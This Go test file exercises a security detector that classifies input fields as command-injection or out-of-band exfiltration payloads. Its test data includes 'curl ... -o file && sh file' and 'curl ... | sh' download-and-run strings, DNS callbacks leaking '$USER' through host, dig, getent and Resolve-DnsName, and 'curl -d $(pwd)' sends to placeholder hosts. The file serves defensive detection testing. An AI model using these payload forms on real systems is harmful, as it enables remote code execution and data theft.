package secvec_tests

import (
	"net/url"
	"strings"
	"testing"

	"github.com/yaklang/minirehs/ragel"
	"github.com/yaklang/secvec/internal/fielddecision"
	"github.com/yaklang/secvec/internal/fieldplan"
	"github.com/yaklang/secvec/projector"
)

func TestLaunchNetworkRoles(t *testing.T) {
	readers := actionInputs(t)
	launch := committedLaunch(t, readers)

	const media = "https://assets.example.invalid/image"
	const dest = "/var/empty/fixture"
	for _, reader := range readers {
		check := func(v string, want int32) {
			t.Helper()
			var got int32
			reader.read(t, []byte(v), func(a ragel.FlowActions) { got = namedRegister(t, a, ragel.TrackRaw, "scalar_launch") })
			if got != want || launch([]byte(v)) != (want != 0) {
				t.Errorf("value %q got %d want %d", v, got, want)
			}
		}
		for _, gap := range []string{" ", "  ", "\t"} {
			field := strings.Join([]string{"curl", media, "-o", dest}, gap)
			check(field, 0)
			check(field+" && sh "+dest, fielddecision.PipelineArgument)
			check(field+" && sh "+dest+".other", 0)
			check(field+" && cat "+dest, 0)
			check(field+" && sh", 0)
			check(field+" & sh "+dest, 0)
			check(field+" || sh", 0)
			check(field+" | wc", 0)
			check(field+" | sh", fielddecision.PipelineArgument)
			check("host"+gap+"$USER.team.invalid", fielddecision.AddressArgument)
			check("host"+gap+"node.team.invalid", 0)
			check("host"+gap+"$SERVICE.team.invalid", 0)
			check("host"+gap+"'$USER.team.invalid'", 0)
			check("host"+gap+"$USER..team.invalid", 0)
			const tagged = "sample.DnsLog.team.invalid"
			for _, argv := range [][]string{
				{"getent", "ahosts", tagged},
				{"busybox", "nslookup", tagged},
				{"dig", "AAAA", tagged},
				{"ping", "-c", "2", "oast17.team.invalid"},
				{"host", "'case.oob.team.invalid'"},
				{"curl", "-s", "https://" + tagged + "/"},
			} {
				check(strings.Join(argv, gap), fielddecision.AddressArgument)
			}
			check(strings.Join([]string{"pwsh", "Resolve-DnsName", tagged}, gap), fielddecision.CommandArgument)
			check(strings.Join([]string{"powershell", "-Command", "Resolve-DnsName", tagged}, gap), fielddecision.CommandArgument)
		}
		for _, s := range []string{
			"host $USER", "host $USER.invalid", "host $USER.team-.invalid", "host $USER.-team.invalid", "host $USER.team.invalid:443",
			"host $USER." + strings.Repeat("a", 64) + ".invalid", "echo host $USER.team.invalid", "host $USER.team.invalid note",
			"curl https://example.invalid/$USER.team.invalid", "curl https://example.invalid/preview | sh notes",
			"host case.oob.invalid", "host node.aoob.team.invalid", "host node.-oob.team.invalid", "host node.oob..invalid",
			"dig TXT sample.dnslog.team.invalid notes", "dig ALIAS sample.dnslog.team.invalid", "dig A node.team.invalid",
			"getent passwd sample.dnslog.team.invalid", "getent hosts", "getent sample.dnslog.team.invalid",
			"curl https://team.invalid/sample.dnslog.team.invalid", "curl https://sample.dnslog.team.invalid/file",
			"ping oast17b.team.invalid", "host oob.team.invalid", "pwsh Resolve-DnsName node.team.invalid",
			"note host sample.dnslog.team.invalid", "echo sample.dnslog.team.invalid", "sample.dnslog.team.invalid",
		} {
			check(s, 0)
		}
	}
}

func TestOutputOperandBoundaries(t *testing.T) {
	launch := committedLaunch(t, actionInputs(t))
	const site = "https://assets.example.invalid/"
	for _, s := range []string{site + "$(pwd)", site + "?name=$(pwd)"} {
		if !processDestination([]byte(s)) {
			t.Errorf("missing output operand %q", s)
		}
	}
	for _, s := range []string{
		site + "$USER", site + "$SERVICE", site + "example/$(pwd)", site + "?name=label",
		site + "?key=$(title)", site + "?key=$(pwd)more", site + "?key=$(pwd)&b=value",
		site + "?name=$(pwd", site + "$(pwd)more", site + "?=$(pwd)",
	} {
		if processDestination([]byte(s)) {
			t.Errorf("accepted an incomplete output role %q", s)
		}
	}
	for _, s := range []string{
		"curl -d search " + site, "curl -d '$(pwd)' " + site,
		"curl -d $(pwd)", "curl -d $(pwd) page", "curl -d $(pwd) " + site + " extra",
		"ping -c1 node.team.invalid", "dig +short node.team.invalid", "dig +short",
	} {
		if launch([]byte(s)) {
			t.Errorf("accepted an unbound request %q", s)
		}
	}
}

// Project the same compiled target role used by a complete field.
func processDestination(b []byte) bool {
	entry, ok := fieldplan.OperandPhrases().Entry("transfer-client")
	if !ok {
		return false
	}
	r := entry.Start()
	f := r.Feed(b, true)
	return f.Status == 0 && f.Output&fieldplan.PhraseTarget != 0
}

func TestLaunchOptionTrackCompleteness(t *testing.T) {
	readers := actionInputs(t)
	reference := committedLaunch(t, readers)
	for _, reader := range readers {
		for _, width := range []int{1, 3, 360, 385, 482, 497, 505} {
			// The option can appear after the decoded prefix consumed by
			// the streaming recognizer. Preserve the trailing argument.
			for _, tail := range []string{"-la ~", "nearest store.", "label later"} {
				b := []byte("ls%20" + strings.Repeat(" ", width) + tail)
				decoded, err := url.PathUnescape(string(b))
				if err != nil {
					t.Fatal(err)
				}
				v := []byte(decoded)
				for i, c := range v {
					v[i] = referenceLowerByte(c)
				}
				want := reference(v)
				var got bool
				reader.read(t, b, func(a ragel.FlowActions) {
					if len(v) == 0 || a.Statistics().NormLen != len(v) {
						t.Fatalf("missing normalized track at width %d", width)
					}
					got = namedRegister(t, a, ragel.TrackDecoded, "scalar_launch") != 0
				})
				if got != want {
					t.Errorf("width %d tail %q got %t want %t", width, tail, got, want)
				}
			}
		}
	}
}

func TestPlainURLLayerExclusions(t *testing.T) {
	for _, reader := range actionInputs(t) {
		for value, want := range map[string]bool{
			"weekly%20status%2E": true,
			"weekly%2Fstatus":    false,
			"weekly%2520status":  false,
			"weekly%20a+b":       false,
			"weekly%20a%00":      false,
			"weekly%20a%25":      false,
			"weekly%20a%zz":      false,
		} {
			b := []byte(value)
			reader.read(t, b, func(a ragel.FlowActions) {
				st := a.Statistics()
				if got := projector.NonTokenURLLayer(len(b), &st); got != want {
					t.Errorf("alphabet exclusion for %q got %t want %t", value, got, want)
				}
				if projector.NonTokenURLLayer(len(b[1:]), &st) {
					t.Errorf("used the mask for a partial field %q", value)
				}
			})
		}
	}
}
